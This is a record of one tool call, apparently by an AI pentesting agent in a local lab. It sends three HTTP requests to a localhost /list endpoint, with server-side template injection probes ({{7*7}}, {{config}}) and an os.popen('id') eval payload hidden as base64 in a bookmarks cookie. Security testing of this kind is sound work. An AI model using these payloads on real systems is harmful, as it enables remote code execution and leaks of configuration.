# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行发送SSTI和eval payload到/list观察响应差异

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行发送SSTI和eval payload到/list观察响应差异","identifier":"send_ssti_eval_payloads","next_movements":[{"id":"ssti_test","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"test_ssti_49\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /list with SSTI {{7*7}} in name field, check if renders as 49\",\"params\":{\"url\":\"http://127.0.0.1:32862/list\",\"method\":\"GET\",\"headers\":\"Cookie: bookmarks=W3sibmFtZSI6ICJ7ezcqN319IiwgInVybCI6ICJodHRwOi8veCJ9XQ==; user=96ad785063674bd9a4ad7ec5febdc48e\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\"},\"depends_on\":[],\"allow_fail\":true},{\"call_id\":\"test_ssti_config\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /list with SSTI {{config}} in name field, check for config leak\",\"params\":{\"url\":\"http://127.0.0.1:32862/list\",\"method\":\"GET\",\"headers\":\"Cookie: bookmarks=W3sibmFtZSI6ICJ7e2NvbmZpZ319IiwgInVybCI6ICJodHRwOi8veCJ9XQ==; user=96ad785063674bd9a4ad7ec5febdc48e\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\"},\"depends_on\":[],\"allow_fail\":true},{\"call_id\":\"test_eval_os\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /list with eval os.popen payload in name field\",\"params\":{\"url\":\"http://127.0.0.1:32862/list\",\"method\":\"GET\",\"headers\":\"Cookie: bookmarks=W3sibmFtZSI6ICJfX2ltcG9ydF9fKCdvcycpLnBvcGVuKCdpZCcpLnJlYWQoKSIsICJ1cmwiOiAiaHR0cDovL3gifV0=; user=96ad785063674bd9a4ad7ec5febdc48e\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\"},\"depends_on\":[],\"allow_fail\":true}]"}
```

